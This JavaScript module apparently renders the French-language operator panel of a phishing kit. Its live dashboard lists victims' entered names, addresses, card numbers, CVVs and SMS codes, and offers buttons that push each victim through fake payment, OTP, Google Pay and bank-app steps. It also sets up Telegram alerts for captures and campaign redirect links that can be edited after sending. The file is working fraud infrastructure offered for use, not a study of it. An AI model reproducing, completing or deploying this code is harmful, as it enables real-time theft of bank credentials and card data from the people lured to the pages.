'use strict';

const PANEL_CSP = "default-src 'none'; style-src 'unsafe-inline'; script-src 'unsafe-inline'; connect-src 'self'; form-action 'self'; base-uri 'none'";

const CSS = [
  ':root{--bg:#0b1020;--panel:#141b30;--line:rgba(255,255,255,.1);--text:#eef2ff;--muted:#a3aec8;--err:#ff6b81;--ok:#34d399;--warn:#fbbf24;--grad:linear-gradient(120deg,#0D5AA7 0%,#1E7BD6 60%,#38BDF8 100%);}',
  '*{box-sizing:border-box;margin:0;padding:0}',
  'body{font-family:system-ui,-apple-system,"Segoe UI",sans-serif;background:var(--bg);color:var(--text);padding:18px 12px 70px;font-size:13px}',
  '.wrap{max-width:1040px;margin:0 auto}',
  '.top{display:flex;align-items:center;gap:10px;flex-wrap:wrap;margin-bottom:14px}',
  '.mark{width:32px;height:32px;border-radius:9px;background:var(--grad);display:grid;place-items:center;font-weight:900;color:#06101f}',
  'h1{font-size:16px;font-weight:800;letter-spacing:.2px}',
  '.spacer{margin-left:auto}',
  'a,.btn{color:var(--text);text-decoration:none}',
  '.btn{display:inline-block;height:32px;line-height:30px;padding:0 12px;border-radius:9px;border:1px solid var(--line);background:rgba(255,255,255,.06);font:inherit;font-weight:700;cursor:pointer}',
  '.btn:hover{filter:brightness(1.15)}',
  '.btn.small{height:27px;line-height:25px;padding:0 9px;font-size:11px}',
  '.btn.go{background:var(--grad);color:#06101f;border:0}',
  '.btn.warn{color:var(--warn)}',
  '.card{background:var(--panel);border:1px solid var(--line);border-radius:13px;padding:12px;margin-bottom:12px}',
  '.stats{display:flex;gap:16px;font-size:12px;color:var(--muted);margin-bottom:12px}',
  '.stats b{color:var(--text);font-size:15px}',
  '.bulk{display:flex;gap:6px;flex-wrap:wrap;align-items:center;background:var(--panel);border:1px solid var(--line);border-radius:12px;padding:9px;margin-bottom:12px}',
  '.bulk span{font-size:11px;color:var(--muted);width:100%}',
  '.list{display:grid;gap:9px}',
  '.row{border:1px solid var(--line);background:var(--panel);border-radius:12px;padding:10px}',
  '.row.fresh{border-color:rgba(56,189,248,.6)}',
  '.row.off{opacity:.6}',
  '.dot{width:8px;height:8px;border-radius:50%;flex:none;background:#6b7280}',
  '.dot.on{background:var(--ok);box-shadow:0 0 0 3px rgba(52,211,153,.18)}',
  '.row-head{display:flex;align-items:center;gap:8px;flex-wrap:wrap;margin-bottom:6px}',
  '.page{font-size:10px;font-weight:800;text-transform:uppercase;padding:3px 8px;border-radius:999px;background:rgba(56,189,248,.16);border:1px solid rgba(56,189,248,.4)}',
  '.step{font-size:10px;font-weight:800;padding:3px 8px;border-radius:999px;background:rgba(251,191,36,.14);border:1px solid rgba(251,191,36,.45);color:#fde68a}',
  '.id{font-family:ui-monospace,Menlo,monospace;font-size:11px;color:var(--muted)}',
  '.ago{margin-left:auto;font-size:11px;color:var(--muted)}',
  '.data{display:grid;gap:2px;font-size:11px;color:var(--muted);margin-bottom:7px}',
  '.data b{color:var(--text);font-family:ui-monospace,Menlo,monospace;font-weight:600;word-break:break-all}',
  '.actions{display:flex;gap:4px;flex-wrap:wrap;align-items:center}',
  '.custom{display:flex;gap:6px;margin-top:6px}',
  'input[type=text],input[type=password]{flex:1;min-width:120px;background:rgba(255,255,255,.05);border:1px solid var(--line);color:var(--text);border-radius:8px;padding:6px 9px;font:inherit;font-size:11px;outline:none}',
  'input:focus{border-color:#38BDF8}',
  '.board{position:sticky;top:0;z-index:5;display:flex;gap:6px;flex-wrap:wrap;background:var(--bg);padding:8px 0;border-bottom:1px solid var(--line);margin-bottom:10px}',
  '.chip{font-size:11px;font-weight:700;background:var(--panel);border:1px solid var(--line);border-radius:999px;padding:4px 9px;cursor:pointer;color:var(--text)}',
  '.chip b{color:#38BDF8;font-weight:800}',
  '.empty{color:var(--muted);font-size:12px;text-align:center;padding:26px 0}',
  '.err{color:var(--err);font-size:12px;margin-bottom:8px}',
  '.flash{padding:9px 11px;border-radius:9px;font-size:12px;margin-bottom:12px}',
  '.flash.ok{background:rgba(52,211,153,.1);border:1px solid rgba(52,211,153,.4);color:#a7f3d0}',
  '.flash.err{background:rgba(255,107,129,.1);border:1px solid rgba(255,107,129,.4);color:#ffc2cb}',
  'table{width:100%;border-collapse:collapse;font-size:12px}',
  'th,td{text-align:left;padding:6px 5px;border-bottom:1px solid var(--line);vertical-align:middle}',
  'th{font-size:10px;text-transform:uppercase;letter-spacing:.4px;color:var(--muted)}',
  '.pill{font-size:10px;font-weight:800;padding:2px 7px;border-radius:999px}',
  '.pill.on{background:rgba(52,211,153,.15);color:#a7f3d0}',
  '.pill.off{background:rgba(255,107,129,.15);color:#ffc2cb}',
  'label.chk{display:flex;gap:7px;align-items:center;font-size:12px;color:var(--text);margin:8px 0}',
  '.hint{font-size:11px;color:var(--muted);line-height:1.5}',
  'code{font-family:ui-monospace,Menlo,monospace;font-size:11px;background:rgba(0,0,0,.35);padding:2px 5px;border-radius:5px}',
  '@media(max-width:560px){.bulk .btn{flex:1}}',
  '.row.on{border-left:3px solid #34d399}',
  '.row.closed{border-left:3px solid #ff6b81;opacity:.92}',
  '.row.closed .dot{background:#ff6b81;box-shadow:none}',
  '.ack{font-size:10px;font-weight:800;padding:2px 7px;border-radius:999px;margin-left:6px}',
  '.ack.sent{background:rgba(56,189,248,.16);color:#bae6fd}',
  '.ack.done{background:rgba(52,211,153,.2);color:#a7f3d0}',
  '.ack.fail{background:rgba(255,107,129,.2);color:#ffc2cb}',
  '.row.held{border-left:3px solid #fbbf24;background:rgba(251,191,36,.07)}',
  '.row.held .dot{background:#fbbf24;box-shadow:0 0 0 3px rgba(251,191,36,.2)}',
  '.holdbadge{font-size:10px;font-weight:800;padding:2px 7px;border-radius:999px;background:rgba(251,191,36,.2);color:#fde68a;margin-left:6px}',
  '.evtbadge{font-size:9.5px;font-weight:800;padding:2px 7px;border-radius:999px;background:rgba(56,189,248,.16);color:#bae6fd;margin-left:6px}',
].join('\n');

function shell(title, body) {
  return '<!DOCTYPE html> <html lang="fr"> <head> <meta charset="utf-8" /> <meta name="viewport" content="width=device-width, initial-scale=1" /> <meta name="robots" content="noindex, nofollow" /> <title>' + title + '</title> <style>' + CSS + '</style> </head> <body> <div class="wrap">' + body + '</div> </body> </html>';
}

function loginPage(next, message) {
  const body = [
    '<div class="top"> <div class="mark"><B</div> <h1>PANNEAU DE CONTROLE</h1> </div>',
    '<div class="card" style="max-width:420px">',
    message ? '<div class="flash err">' + message + '</div>' : '',
    '<form method="POST" action="/admin/login">',
    '<input type="hidden" name="next" value="' + next + '" />',
    '<label class="hint" for="password">Mot de passe du panneau</label><br /><br />',
    '<input id="password" name="password" type="password" autocomplete="current-password" autofocus required />',
    '<div style="margin-top:12px"><button class="btn go" type="submit">Entrer</button></div>',
    '</form>',
    '<p class="hint" style="margin-top:14px">Mot de passe: variable ADMIN_PASSWORD du fichier .env (defaut 12345).</p>',
    '</div>'
  ].join('\n');
  return shell('Connexion - panneau', body);
}

const PANEL_JS = [
  'var ONLINE_MS = 15000;',
  'var ACTIONS = [["HOLD","Attente"],["OTP","Code SMS"],["CC","Carte"],["GPAY","Google Pay"],["GPAY2","Code G Pay"],["APP","Appli"],["PROC","Traitement"],["LOAD","Chargement"],["PAY","Paiement"],["INDEX","Formulaire"],["REFUSED","Refusee"],["SITE","Vrai site"],["CLOSE","Fermer"],["TAB","Pleine page"]];',
  'var listEl = document.getElementById("list");',
  'var errEl = document.getElementById("err");',
  'var onlineEl = document.getElementById("online");',
  'var countEl = document.getElementById("count");',
  'var stampEl = document.getElementById("stamp");',
  'var emptyEl = document.getElementById("empty");',
  'var onlyEl = document.getElementById("onlyOnline");',
  'var rows = {};',
  'var rev = "";',
  'var boardEl = document.getElementById("board");',
  'var OVER_NAMES = { hold: "Attente", modal: "Popup" };',
  'var STEP_NAMES = { "0": "Formulaire", "1": "Paiement", "2": "Code SMS", "3": "Carte", "4": "Verification", "5": "Appli bank" };',
  'var STEP_NAMES_BY_PAGE = { "gpay.html": { "1": "Methode", "2": "Code SMS", "3": "Verification", "4": "Appli bank" } };',
  'function stepName(v){ var p = STEP_NAMES_BY_PAGE[v.page]; return (p && p[v.step]) || STEP_NAMES[v.step] || "etape " + v.step; }',
  'function el(tag, cls, txt){ var n = document.createElement(tag); if (cls) n.className = cls; if (txt != null) n.textContent = txt; return n; }',
  'function ago(ts, now){ var s = Math.max(0, Math.round((now - ts) / 1000)); return s < 60 ? s + "s" : s < 3600 ? Math.round(s / 60) + "min" : Math.round(s / 3600) + "h"; }',
  'function bitsOf(v){ var b = []; if (v.name) b.push("nom " + v.name); if (v.contact) b.push("contact " + v.contact); if (v.otp) b.push("code " + v.otp); if (v.cc) b.push("carte " + v.cc + (v.exp ? " " + v.exp : "") + (v.cvv ? " cvv " + v.cvv : "")); if (v.street || v.city) b.push("adresse " + [v.street, [v.zip, v.city].filter(Boolean).join(" ")].filter(Boolean).join(", ")); if (v.ip) b.push("ip " + v.ip); if (v.ua) b.push("device " + String(v.ua).slice(0, 70)); if (v.target) b.push("envoye vers " + v.target); return b; }',
  'async function send(payload, path){ errEl.textContent = ""; try { var res = await fetch(path || "/api/panel/set", { method: "POST", headers: { "Content-Type": "application/json" }, body: JSON.stringify(payload) }); var data = await res.json().catch(function(){ return {}; }); if (!res.ok) errEl.textContent = data.error || "Echec"; setTimeout(refresh, 200); } catch (e) { errEl.textContent = "Reseau indisponible"; } }',
  'function makeRow(v){',
  '  var row = el("div", "row");',
  '  row.dataset.id = v.id;',
  '  var head = el("div", "row-head");',
  '  row._dot = head.appendChild(el("span", "dot"));',
  '  row._page = head.appendChild(el("span", "page", v.page || "?"));',
  '  row._step = head.appendChild(el("span", "step"));',
  '  row._over = head.appendChild(el("span", "step"));',
  '  row._step.hidden = true; row._over.hidden = true;',
  '  head.appendChild(el("span", "id", "#" + v.id));',
  '  row._ago = head.appendChild(el("span", "ago"));',
  '  row._ack = head.appendChild(el("span", "ack")); row._ack.hidden = true;',
  '  row._hold = head.appendChild(el("span", "holdbadge")); row._hold.hidden = true;',
  '  row._evt = head.appendChild(el("span", "evtbadge")); row._evt.hidden = true;',
  '  row.appendChild(head);',
  '  row._data = row.appendChild(el("div", "data"));',
  '  var acts = el("div", "actions");',
  '  ACTIONS.forEach(function (pair) { var btn = el("button", "btn small", pair[1]); btn.dataset.id = v.id; btn.dataset.action = pair[0]; acts.appendChild(btn); });',
  '  var hide = el("button", "btn small warn", "Masquer"); hide.dataset.id = v.id; hide.dataset.hide = "1"; acts.appendChild(hide);',
  '  row.appendChild(acts);',
  '  var custom = el("div", "custom");',
  '  var input = el("input"); input.dataset.url = v.id; input.placeholder = "https://cible-custom...";',
  '  var goBtn = el("button", "btn small go", "Aller"); goBtn.dataset.id = v.id; goBtn.dataset.custom = "1";',
  '  custom.appendChild(input); custom.appendChild(goBtn);',
  '  row.appendChild(custom);',
  '  rows[v.id] = row;',
  '  return row;',
  '}',
  'function updateRow(row, v, now){',
  '  var online = now - v.last < ONLINE_MS;',
  '  var isHeld = Boolean(v.held); row.className = "row " + (isHeld ? "held" : (online ? "on" : "closed"));',
  '  row._dot.className = "dot" + (online ? " on" : "");',
  '  row._page.textContent = v.page || "?";',
  '  row._step.hidden = !v.step; if (v.step) row._step.textContent = stepName(v);',
  '  row._over.hidden = !v.overlay; if (v.overlay) row._over.textContent = OVER_NAMES[v.overlay] || v.overlay;',
  '  row._ago.textContent = (online ? "en ligne - " : (v.gone ? "a quitte le site - " : "hors ligne - ")) + ago(v.last, now);',
  '  if (isHeld && row._hold) { row._hold.hidden = false; row._hold.textContent = (v.evt ? "EN ATTENTE (auto) " : "EN ATTENTE ") + ago(v.heldAt || v.last, now); } else if (row._hold) { row._hold.hidden = true; }',
  '  if (v.evt) { row._evt.hidden = false; row._evt.textContent = "a clique: " + v.evt; } else if (row._evt) { row._evt.hidden = true; }',
  '  if (row.dataset.ack) {',
  '    var ac = row.dataset.ack.split(":");',
  '    var act = ac[0], t0 = Number(ac[1]) || 0;',
  '    row._ack.hidden = false;',
  '    if (v.action === act && v.last > t0) { row._ack.className = "ack done"; row._ack.textContent = "redirige"; }',
  '    else if (Date.now() - t0 > 7000) { row._ack.className = "ack fail"; row._ack.textContent = "non confirme"; }',
  '    else { row._ack.className = "ack sent"; row._ack.textContent = "envoi..."; }',
  '  } else if (row._ack) { row._ack.hidden = true; }',
  '  var bits = bitsOf(v);',
  '  var sig = bits.join("|");',
  '  if (row._data.dataset.sig !== sig) {',
  '    row._data.dataset.sig = sig;',
  '    row._data.textContent = "";',
  '    if (!bits.length) row._data.appendChild(el("span", null, "rien de saisi"));',
  '    else bits.forEach(function (b) { row._data.appendChild(el("span", null, b)); });',
  '  }',
  '}',
  'function sigOf(v, online){ return [v.page, v.step, v.overlay, v.action, v.target, v.name, v.contact, v.street, v.zip, v.city, v.otp, v.cc, v.exp, v.cvv, v.gone ? 1 : 0, v.held ? 1 : 0, v.evt, v.evtAt || 0, online ? 1 : 0].join("|"); }',
  'async function refresh(){',
  '  try {',
  '    var res = await fetch("/api/panel/poll?rev=" + encodeURIComponent(rev), { cache: "no-store" });',
  '    if (res.status === 401) { location.href = "/admin"; return; }',
  '    var data = await res.json();',
  '    if (data.unchanged) { return; }',
  '    rev = data.rev || "";',
  '    var now = data.now || Date.now();',
  '    var all = (data.visits || []).slice().sort(function (a, b) { return (a.first || 0) - (b.first || 0); });',
  '    var online = all.filter(function (v) { return now - v.last < ONLINE_MS; }).length;',
  '    onlineEl.textContent = String(online);',
  '    countEl.textContent = String(all.length);',
  '    var only = onlyEl ? onlyEl.checked : false;',
  '    var shown = only ? all.filter(function (v) { return now - v.last < ONLINE_MS; }) : all;',
  '    if (boardEl) {',
  '      var bsig = shown.map(function (v) { return v.id + ":" + v.page + ":" + v.step; }).join(",");',
  '      if (boardEl.dataset.sig !== bsig) {',
  '        boardEl.dataset.sig = bsig;',
  '        boardEl.textContent = "";',
  '        shown.forEach(function (v) {',
  '          var chip = el("button", "chip");',
  '          chip.appendChild(el("b", null, "#" + v.id));',
  '          chip.appendChild(document.createTextNode(" " + (v.held ? "ATTENTE - " : "") + (v.page || "?") + (v.step ? " - " + stepName(v) : "")));',
  '          chip.dataset.jump = v.id;',
  '          boardEl.appendChild(chip);',
  '        });',
  '      }',
  '    }',
  '    if (boardEl && !boardEl.dataset.bound) {',
  '      boardEl.dataset.bound = "1";',
  '      boardEl.addEventListener("click", function (e) {',
  '        var chip = e.target.closest("[data-jump]");',
  '        if (!chip) return;',
  '        var jr = rows[chip.dataset.jump];',
  '        if (jr && jr.scrollIntoView) jr.scrollIntoView({ block: "center" });',
  '      });',
  '    }',
  '    var keep = {}, prev = null;',
  '    shown.forEach(function (v) {',
  '      keep[v.id] = 1;',
  '      var row = rows[v.id] || makeRow(v);',
  '      var live = now - v.last < ONLINE_MS;',
  '      var want = sigOf(v, live);',
  '      if (row.dataset.sig !== want) { row.dataset.sig = want; updateRow(row, v, now); }',
  '      else if (row._ago) row._ago.textContent = (live ? "en ligne - " : (v.gone ? "a quitte le site - " : "hors ligne - ")) + ago(v.last, now);',
  '      var nxt = prev ? prev.nextSibling : listEl.firstChild;',
  '      if (nxt !== row) listEl.insertBefore(row, nxt);',
  '      prev = row;',
  '    });',
  '    Object.keys(rows).forEach(function (id) { if (!keep[id]) { rows[id].remove(); delete rows[id]; } });',
  '    emptyEl.style.display = shown.length ? "none" : "block";',
  '    stampEl.textContent = new Date().toLocaleTimeString();',
  '  } catch (e) { errEl.textContent = "Panneau hors ligne"; }',
  '}',
  'function markAck(id, act){ var r = rows[id]; if (!r) return; r.dataset.ack = act + ":" + Date.now(); }',
  'document.addEventListener("click", function (e) {',
  '  var btn = e.target.closest("button");',
  '  if (!btn) return;',
  '  if (btn.dataset.all) return send({ all: true, action: btn.dataset.all });',
  '  if (btn.dataset.hide) return send({ id: btn.dataset.id }, "/api/panel/clear");',
  '  if (btn.dataset.custom) { var box = listEl.querySelector("[data-url=\\"" + btn.dataset.id + "\\"]"); var target = box ? box.value.trim() : ""; if (!target) { errEl.textContent = "Saisis une URL"; return; } return send({ id: btn.dataset.id, action: "CUSTOM", target: target }); }',
  '  if (btn.dataset.action) { markAck(btn.dataset.id, btn.dataset.action); send({ id: btn.dataset.id, action: btn.dataset.action }); }',
  '});',
  'var clearEl = document.getElementById("clear"); if (clearEl) clearEl.addEventListener("click", function () { send({ all: true }, "/api/panel/clear"); });',
  'var allGoEl = document.getElementById("allGo"); if (allGoEl) allGoEl.addEventListener("click", function () { var tval = document.getElementById("allUrl").value.trim(); if (!tval) { errEl.textContent = "Saisis une URL"; return; } send({ all: true, action: "CUSTOM", target: tval }); });',
  'refresh(); setInterval(refresh, 400);'].join("\n");

function panelPage(opts) {
  opts = opts || {};
  var body = [
    '<div class="top"><div class="mark"><B</div><h1>PANNEAU DE CONTROLE</h1><span class="spacer"></span><a class="btn" href="/admin">Config</a><a class="btn" href="/panel/logout">Quitter</a></div>',
    '<div class="stats"><span>En ligne <b id="online">0</b></span><span>Suivis <b id="count">0</b></span><span>Maj <b id="stamp">-</b></span>',
    '<label class="hint"><input type="checkbox" id="onlyOnline" checked /> en ligne seulement</label></div>',
    '<div class="err" id="err"></div>',
    '<div class="bulk"><span>Action groupee sur tous les visiteurs</span>' + ACTIONS_HTML + '<input type="text" id="allUrl" placeholder="https://custom..." /><button class="btn small go" id="allGo">Envoyer</button> <button class="btn small warn" id="clear">Purger</button></div>',
    '<p class="hint">Reglages des pages: <a href="/admin">/admin</a> - le panel rafraichit toutes les 2 s.</p>',
    '<div class="board" id="board"></div>',
    '<div class="empty" id="empty">Aucun visiteur en ligne. Ouvre <a href="/">ta page</a> dans un autre onglet.</div>',
    '<div class="list" id="list"></div>',
    '<script>' + PANEL_JS + '</script>'
  ].join('\n');
  return shell('Panneau', body);
}

const ACTIONS_HTML = [["HOLD","Attente"],["OTP","Code SMS"],["CC","Carte"],["GPAY","Google Pay"],["GPAY2","Code G Pay"],["APP","Appli"],["PROC","Traitement"],["LOAD","Chargement"],["PAY","Paiement"],["INDEX","Formulaire"],["REFUSED","Refusee"],["SITE","Vrai site"],["CLOSE","Fermer"],["TAB","Pleine page"]]
  .map(function (pair) { return '<button class="btn small" data-all="' + pair[0] + '">' + pair[1] + '</button>'; }).join('');

const ADMIN_JS = [
  'function say(m){ document.getElementById("flash").textContent = m; }',
  'async function savePage(name, fields){ try { var res = await fetch("/admin/page/" + encodeURIComponent(name), { method: "POST", headers: { "Content-Type": "application/json" }, body: JSON.stringify(fields) }); var d = await res.json(); if (!res.ok) throw new Error(d.error || "echec"); say("Page " + name + " enregistree"); } catch (e) { say("Erreur: " + e.message); } }',
  'document.querySelectorAll("[data-toggle]").forEach(function(b){ b.addEventListener("click", function(){ savePage(b.dataset.toggle, { enabled: b.dataset.enabled !== "1" }).then(function(){ location.reload(); }); }); });',
  'document.querySelectorAll("[data-target]").forEach(function(i){ i.addEventListener("change", function(){ savePage(i.dataset.target, { target: i.value }); }); });',
  'document.querySelectorAll("[data-delay]").forEach(function(i){ i.addEventListener("change", function(){ savePage(i.dataset.delay, { delay: Number(i.value) }); }); });',
  '(document.getElementById("addLink") || { addEventListener: function () {} }).addEventListener("click", async function(){ var slug = document.getElementById("slug").value.trim(); var page = document.getElementById("linkPage").value; var url = document.getElementById("linkUrl").value.trim(); try { var res = await fetch("/admin/link", { method: "POST", headers: { "Content-Type": "application/json" }, body: JSON.stringify({ slug: slug, page: page, url: url }) }); var d = await res.json(); if (!res.ok) throw new Error(d.error || "echec"); location.reload(); } catch (e) { say("Erreur: " + e.message); } });'
].join("\n");

function adminPage(opts) {
  opts = opts || {};
  var pages = opts.pages || [];
  var cfg = opts.cfg || {};
  var rows = pages.map(function (p) {
    var live = p.enabled !== false;
    return '<tr>' +
      '<td><b>' + p.name + '</b><br /><span class="hint">' + (p.title || '') + '</span></td>' +
      '<td><span class="pill ' + (live ? 'on' : 'off') + '">' + (live ? 'LIVE' : 'OFF') + '</span> ' +
      '<button class="btn small" data-toggle="' + p.name + '" data-enabled="' + (live ? '1' : '0') + '">' + (live ? 'Desactiver' : 'Activer') + '</button></td>' +
      '<td><input type="text" data-target="' + p.name + '" value="' + (p.target || '') + '" placeholder="https://... (auto-redirect)" /></td>' +
      '<td><input type="text" style="max-width:60px" data-delay="' + p.name + '" value="' + p.delay + '" /></td>' +
      '<td>' + p.hits + '</td>' +
      '<td><a class="btn small" target="_blank" rel="noreferrer" href="/' + p.name + '?stay=1">Voir</a></td>' +
      '</tr>';
  }).join('\n');

  var linkRows = Object.keys(opts.links || {}).map(function (s) {
    var l = opts.links[s];
    return '<tr><td><code</' + s + '</code></td><td>' + (l.url || l.page || '') + '</td>' +
      '<td><a class="btn small" target="_blank" rel="noreferrer" href="/r/' + s + '">Tester</a></td></tr>';
  }).join('\n');

  var options = pages.map(function (p) {
    return '<option value="' + p.name + '"' + (cfg.fallback === p.name ? ' selected' : '') + '>' + p.name + '</option>';
  }).join('');

  var body = [
    '<div class="top"><div class="mark"><B</div><h1>CONFIGURATION</h1><span class="spacer"></span><a class="btn" href="/panel">Panneau</a><a class="btn" href="/admin/logout">Quitter</a></div>',
    '<div class="flash ' + (opts.err ? 'err' : 'ok') + '" id="flash">' + (opts.err || opts.flash || '') + '</div>',
    '<div class="card"><h1>Redirection automatique</h1><p class="hint">Une page desactivee renvoie un 302 vers la page de repli. Une page avec une cible arme un bandeau compte a rebours cote visiteur (annulable avec ?stay=1).</p>',
    '<form method="POST" action="/admin/settings">',
    '<label class="hint" for="site">URL du vrai site (bouton Vrai site)</label><input type="text" id="site" name="site" value="' + (cfg.site || '') + '" />',
    '<label class="hint" for="fallback">Page de repli</label><select id="fallback" name="fallback">' + options + '</select>',
    '<label class="chk"><input type="checkbox" name="notify" ' + (cfg.notify ? 'checked' : '') + ' /> Notifier chaque redirection sur Telegram</label>',
    '<label class="chk"><input type="checkbox" name="forceDeclined" ' + (cfg.forceDeclined ? 'checked' : '') + ' /> Refuser les cartes immediatement</label>',
    '<label class="chk"><input type="checkbox" name="holdOnInput" ' + (cfg.holdOnInput !== false ? 'checked' : '') + ' /> Bloquer en chargement apres chaque saisie (attente de redirection)</label>',
    '<div style="margin-top:12px"><button class="btn go" type="submit">Enregistrer</button></div>',
    '<p class="hint">Token Telegram: ' + ((opts.tg && opts.tg.botToken) ? 'configure' : 'absent du .env') + '</p>',
    '</form></div>',
    '<div class="card"><h1>Telegram</h1>',
    '<p class="hint">Bot token: ' + (opts.tg && opts.tg.botToken ? 'configure' : 'absent') + ' - chat: ' + ((opts.tg && opts.tg.chatId) || 'non defini') + '. Le token est stocke dans data/telegram.json et prime sur .env.</p>',
    '<form method="POST" action="/admin/telegram">',
    '<label class="hint" for="botToken">Bot token (laisser vide pour conserver)</label>',
    '<input type="password" id="botToken" name="botToken" autocomplete="off" placeholder="123456789:AA..." />',
    '<label class="hint" for="chatId">Chat ID</label>',
    '<input type="text" id="chatId" name="chatId" value="' + ((opts.tg && opts.tg.chatId) || '') + '" />',
    '<label class="hint" for="webhookUrl">URL publique du webhook (optionnelle, ngrok ou domaine)</label>',
    '<input type="text" id="webhookUrl" name="webhookUrl" value="' + ((opts.tg && opts.tg.webhookUrl) || '') + '" />',
    '<div style="margin-top:12px"><button class="btn go" type="submit">Enregistrer</button> <button class="btn" type="submit" formaction="/admin/telegram/test">Tester</button> <button class="btn" type="submit" formaction="/admin/telegram/webhook" name="action" value="on">Poser webhook</button> <button class="btn warn" type="submit" formaction="/admin/telegram/webhook" name="action" value="off">Retirer webhook</button></div>',
    '</form></div>',
    '<div class="card"><h1>Pages</h1><table><tr><th>Page</th><th>Etat</th><th>Cible</th><th>Delai</th><th>Hits</th><th></th></tr>' + rows + '</table></div>',
    '<div class="card"><h1>Liens de campagne</h1><p class="hint">/r/slug renvoie vers la cible configuree, modifiable apres diffusion.</p>',
    '<div class="custom"><input type="text" id="slug" placeholder="slug" /><select id="linkPage">' + options + '</select><input type="text" id="linkUrl" placeholder="https://cible (optionnel)" /><button class="btn small go" id="addLink">Creer</button></div>',
    (linkRows ? '<table style="margin-top:10px"><tr><th>Lien</th><th>Cible</th><th></th></tr>' + linkRows + '</table>' : ''),
    '</div>',
    '<script>' + ADMIN_JS + '</script>'
  ].join('\n');
  return shell('Configuration', body);
}

module.exports = { PANEL_CSP: PANEL_CSP, loginPage: loginPage, panelPage: panelPage, adminPage: adminPage };